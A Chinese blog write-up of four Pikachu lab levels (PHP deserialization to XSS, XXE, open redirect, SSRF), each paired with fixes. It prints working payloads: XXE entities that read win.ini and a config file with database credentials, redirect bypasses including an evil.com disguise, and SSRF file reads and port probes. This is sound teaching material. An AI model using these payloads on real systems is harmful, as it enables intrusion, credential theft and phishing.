---
title: "Pikachu 靶场实战：反序列化、XXE、跳转与 SSRF"
date: 2026-12-04
slug: pikachu-unserialize-xxe-redirect-ssrf
description: "四关看着互不相干，本质是同一句话：程序把用户给的「字符串」当成了「指令」。反序列化把字符串还原成对象，XXE 让解析器去读文件，跳转把参数原样塞进 Location，SSRF 拿参数替服务器发请求。"
categories:
    - 网络安全
tags:
    - PHP反序列化
    - XXE
    - URL重定向
    - SSRF
    - Pikachu
---

这四关的共同点不是技术，而是**信任边界画错了位置**：用户输入本该只是"数据"，却被当成了"指令"——`unserialize()` 把它还原成对象，XML 解析器把它当成实体声明，`header()` 把它当成跳转目的地，`curl` / `file_get_contents` 把它当成请求地址。

<!--more-->

## 一、PHP 反序列化：把字符串还原成对象

### 1.1 关卡逻辑

```php
class S{
    var $test = "pikachu";
    function __construct(){
        echo $this->test;
    }
}

if(isset($_POST['o'])){
    $s = $_POST['o'];
    if(!@$unser = unserialize($s)){
        $html.="<p>大兄弟,来点劲爆点儿的!</p>";
    }else{
        $html.="<p>{$unser->test}</p>";
    }
}
```

三个关键点：

1. `unserialize()` 直接吞 POST 参数，攻击者能自定义对象的**每一个属性**；
2. 类 `S` 只有 `__construct`，而**反序列化不会调用构造函数**，也没有 `__destruct` / `__wakeup`，所以这里不存在代码执行，只能控制 `$test`；
3. `$test` 被原样拼进 `<p>`，没有 `htmlspecialchars()`。

属性可控 + 输出不转义 = 一次反射型 XSS。

<!-- 截图位置：提交长度错误的 payload，页面提示"大兄弟,来点劲爆点儿的!" -->
![长度对不上时 unserialize 直接失败](unser-fail.png)

### 1.2 构造 payload

```
O:1:"S":1:{s:4:"test";s:29:"<script>alert('xss')</script>";}
```

逐段拆开看：

| 片段 | 含义 |
| --- | --- |
| `O:1:"S"` | 对象（Object），类名长度 1，类名 `S` |
| `:1:` | 该对象有 1 个属性 |
| `{s:4:"test";s:29:"...";}` | 属性名是长度 4 的字符串 `test`，值是长度 29 的字符串 |
| `}` | 对象结束 |

**长度必须精确到字节**。`<script>alert('xss')</script>` 正好 29 个字符，写成 19（也就是默认示例 `ricky is handsome` 的长度）会直接解析失败，只能看到"大兄弟"。

提交正确 payload 后，响应正文里是：

```html
<p><script>alert('xss')</script></p>
```

<!-- 截图位置：正确 payload 提交后，响应正文里 <script> 被原样输出、没有转义 -->
![响应中 payload 原样落进 <p> 标签](unser-src.png)

浏览器读到这段就执行，弹窗出现即通关。同族的 `<img src=x onerror=alert(1)>` 长度是 28，效果一样，长度写错就只显示一张破图——这关最容易错的地方始终是数字，不是语法。

### 1.3 修复

- 不要接受外部传入的序列化数据，跨语言传输一律用 JSON；
- 必须用时限制类：`unserialize($s, ['allowed_classes' => false])`；
- 输出统一 `htmlspecialchars($str, ENT_QUOTES, 'UTF-8')`。

## 二、XXE：让 XML 解析器替你去读文件

### 2.1 关卡逻辑

```php
if(isset($_POST['submit']) and $_POST['xml'] != null){
    $xml = $_POST['xml'];
    $data = @simplexml_load_string($xml,'SimpleXMLElement',LIBXML_NOENT);
    if($data){
        $html.="<pre>{$data}</pre>";
    }else{
        $html.="<p>XML声明、DTD文档类型定义、文档元素这些都搞懂了吗?</p>";
    }
}
```

`LIBXML_NOENT` 的意思是"替换实体"。libxml 2.9 之后默认不再解析外部实体，加上这个参数等于把门重新推开——这是整关唯一的开关。

### 2.2 先验证实体真的会被替换

```xml
<?xml version="1.0"?><!DOCTYPE note [<!ENTITY hacker "ESHLkangi">]><name>&hacker;</name>
```

输出 `ESHLkangi`。内部实体生效，说明 DTD 里的声明会被解析、`&hacker;` 会被替换成实体值。

### 2.3 换成外部实体，读系统文件

```xml
<?xml version="1.0"?><!DOCTYPE note [<!ENTITY f SYSTEM "file:///C:/Windows/win.ini">]><x>&f;</x>
```

页面回显 win.ini 全文，开头就是 `; for 16-bit app support`。`SYSTEM` 后面跟什么协议，解析器就去取什么资源。

注意输入框是**单行**的，payload 必须写成一行，换行会被截断导致解析失败。

### 2.4 读 PHP 源码要绕一层

直接把 `file://` 指向 `.php` 是没有输出的：PHP 源码里全是 `<`、`&`，塞进 XML 就破坏了文档结构，解析器直接报错。

改用 `php://filter` 先 base64 编码再读：

```xml
<?xml version="1.0"?><!DOCTYPE note [<!ENTITY f SYSTEM "php://filter/read=convert.base64-encode/resource=D:/phpstudy_pro/WWW/pikachu/inc/config.inc.php">]><x>&f;</x>
```

回显一大串 base64，控制台解码：

```javascript
new TextDecoder('utf-8').decode(Uint8Array.from(atob("粘base64"), c => c.charCodeAt(0)))
```

<!-- 截图位置：XXE 回显的 base64，以及控制台解码后看到的数据库配置 -->
![XXE 读到 config.inc.php 里的数据库配置](xxe-decode.png)

不套 `TextDecoder` 直接用 `atob` 会看到 `é­` 这类乱码——`atob` 按 Latin-1 逐字节还原，UTF-8 中文被打散成单字节，必须再转一次编码。

解出来的东西：

```php
define('DBHOST', '127.0.0.1');
define('DBUSER', 'root');
define('DBPW',   'root');
define('DBNAME', 'pikachu');
define('DBPORT', '3306');
```

这组 `root/root` 和"不安全文件下载"里下载到的 `config.inc.php`、以及"文件包含"里读到的内容完全一致——**同一个凭据有至少三条获取路径**，真实环境里攻击者不会只试一条。

### 2.5 修复

- 不用 `LIBXML_NOENT`，PHP 8 起默认不再加载外部实体，老版本显式 `libxml_disable_entity_loader(true)`；
- 解析前过滤 `DOCTYPE` / `ENTITY` 关键字；
- 需要 XML 的接口改用 JSON，或用白名单校验标签结构。

## 三、URL 重定向：一个 header 就把人送走

### 3.1 关卡逻辑

```php
if(isset($_GET['url']) && $_GET['url'] != null){
    $url = $_GET['url'];
    if($url == 'i'){
        $html.="<p>好的,希望你能坚持做你自己!</p>";
    }else {
        header("location:{$url}");
    }
}
```

除了 `i` 这个特殊分支，其余输入一个字都不改地进了 `Location`。

### 3.2 先看正常功能，再看 302

点"像秋天的风一样的少年"，地址栏变成 `?url=unsafere.php`，跳到同目录的介绍页。网络面板里这条请求是 **302**，响应头 `Location: unsafere.php`——跳转由服务端完成，浏览器只是执行。

把参数换成外站：

```
urlredirect.php?url=https://www.baidu.com
```

状态码还是 302，`Location` 变成 `https://www.baidu.com`，页面直接落到百度首页。

<!-- 截图位置：DevTools 标头面板，302 + Location: https://www.baidu.com -->
![302 跳转的响应头里 Location 被参数直接控制](redirect-302.png)

顺带说一句，这个响应里还有 `Server: Apache/2.4.39 (Win64)` 和 `X-Powered-By: PHP/5.6.9`，等于跳转和信息泄露一起送。

### 3.3 常见的三处变形

| 写法 | 作用 |
| --- | --- |
| `?url=//www.baidu.com` | 协议相对，绕过只查 `http://` 关键字的过滤 |
| `?url=https://www.baidu.com@evil.com` | `@` 前面被当作用户名，实际访问 `evil.com`，地址栏开头像百度 |
| `?url=%2f%2fwww.baidu.com` | 编码后的 `//`，绕过基于字符串匹配的检查 |

第三种在浏览器里同样会跳出去，因为解码在判断之前发生。

### 3.4 危害在哪

单独看，"跳到别的网站"似乎无伤大雅。它的价值在于**伪装**：用户在聊天窗口、邮件、二维码里看到的是本站域名，点开后被送到一个一比一的仿冒登录页，输完账号密码就进了攻击者手里。链接可信度完全来自那个 `localhost`。

### 3.5 修复

- 跳转目标走白名单，只允许站内相对路径；
- 必须支持外部域名时，`parse_url()` 取 host 与当前域名严格比对；
- 显式拒绝以 `//`、`\\`、`http` 之外协议开头的值；
- 先 `urldecode` 规范化再判断，避免编码绕过。

## 四、SSRF：服务器替你发请求

### 4.1 两种写法，两条利用路径

Pikachu 给了两个页面，一个用 `curl_exec()`，一个用 `file_get_contents()`。参数名不同、危害侧重也不同。

### 4.2 curl 版：能换协议、能扫端口

```php
$URL = $_GET['url'];
$CH = curl_init($URL);
curl_setopt($CH, CURLOPT_HEADER, FALSE);
curl_setopt($CH, CURLOPT_SSL_VERIFYPEER, FALSE);
$RES = curl_exec($CH);
echo $RES;
```

先跑正常功能：`?url=http://127.0.0.1/pikachu/vul/ssrf/ssrf_info/info1.php`，页面出现普希金的诗。诗**不是浏览器取的**，是服务器用 curl 请求自己、再把结果转给你。

换成 file 协议：

```
ssrf_curl.php?url=file:///C:/Windows/win.ini
```

页顶飞出 `; for 16-bit app support [fonts] [extensions] ...`，服务器本地文件被读出来了。

<!-- 截图位置：curl 版用 file:// 读取 win.ini，内容出现在页面顶部 -->
![file 协议读服务器本地文件](ssrf-winini.png)

再拿它当端口扫描器：

```
ssrf_curl.php?url=http://127.0.0.1:3306/
```

回显是一段乱码，但里面夹着 `5.7.26`、`mysql_native_password`、`Got packets out of order`。这是 MySQL 收到 HTTP 请求时回的握手包和报错——**一次 GET 既确认了端口开放，又拿到了服务版本**。

<!-- 截图位置：3306 端口回显，能看到 MySQL 版本号与认证插件名 -->
![端口探测：3306 的握手包直接暴露 MySQL 版本](ssrf-port.png)

对照组换成 `:6379`（Redis 没装），页面顶部一片空白。判据很简单：**有内容 = 端口开，空白 = 端口关**。

### 4.3 file_get_contents 版：能读文件、能读源码

```php
if(isset($_GET['file']) && $_GET['file'] !=null){
    $filename = $_GET['file'];
    $str = file_get_contents($filename);
    echo $str;
}
```

`?file=C:/Windows/win.ini` 一样能读。真正的独门武器是伪协议：

```
ssrf_fgc.php?file=php://filter/read=convert.base64-encode/resource=ssrf_fgc.php
```

回显本文件自己的 base64 源码，解码后能看到：

```php
//读取PHP文件的源码:php://filter/read=convert.base64-encode/resource=ssrf.php
$filename = $_GET['file'];
$str = file_get_contents($filename);
```

出题人干脆把 payload 写在注释里了——这关考的不是"找洞"，而是"看懂这行代码允许了什么"。

<!-- 截图位置：控制台里 base64 解码出的 ssrf_fgc.php 源码 -->
![php://filter 读出的源码，注释里就写着这个 payload](ssrf-src.png)

两个细节值得记：

- curl 拿回来的是纯文本，直接 `echo` 进 HTML，**换行全被折叠成一行**；
- 超长的 base64 没有断行，会把页面撑出横向滚动条，内容被推到右侧看不见。

这两点都是"输出既不转义也不包裹"的直接后果——同一类问题换个 payload 就是 XSS。

### 4.4 两关的差别

| | `curl_exec()` | `file_get_contents()` |
| --- | --- | --- |
| 可用协议 | http、https、file、gopher、dict、telnet | http、https、ftp、file、`php://` 等封装 |
| 能否构造任意 TCP | 能（`gopher://` 打 Redis、FastCGI） | 不能 |
| 能否读 PHP 源码 | 不能（`file://` 拿到的是解析后的内容） | 能（`php://filter`） |
| 能否读本地任意文件 | 能 | 能 |

一句话总结：**curl 强在打协议，file_get_contents 强在读文件**。这也是 XXE 那关读源码同样要用 `php://filter` 的原因——PHP 源码必须先编码，才能安全地塞进另一个解析器。

### 4.5 修复

- 协议白名单，只允许 http/https，显式禁掉 `file`、`gopher`、`dict`、`php`；
- 解析目标地址后校验 IP 不在内网段（10/8、172.16/12、192.168/16、127/8、169.254/16），并防 DNS 重绑定；
- 关闭跳转跟随（`CURLOPT_FOLLOWLOCATION = false`），避免 302 把请求带去内网；
- 设置连接超时和返回体大小上限，让它扫不动、也读不完。

## 五、四关其实是同一道题

把 payload 摆在一起看：

```php
O:1:"S":1:{s:4:"test";s:29:"<script>alert('xss')</script>";}
<!ENTITY f SYSTEM "file:///C:/Windows/win.ini">
urlredirect.php?url=https://www.baidu.com
ssrf_curl.php?url=http://127.0.0.1:3306/
```

四种语法，一个意思：**用户输入走进了不该去的执行位置**。反序列化进了对象的属性，实体声明进了 XML 解析器，URL 进了响应头，地址进了 curl。

对应的防御也就三条，反复用而已：

1. **类型**——能不反序列化就不反序列化，能不接受 XML 就用 JSON；
2. **白名单**——跳转域名、请求协议、目标 IP，列出来比黑名单靠谱；
3. **转义**——所有落进 HTML 的输出统一处理，别指望"这里应该不会有尖括号"。
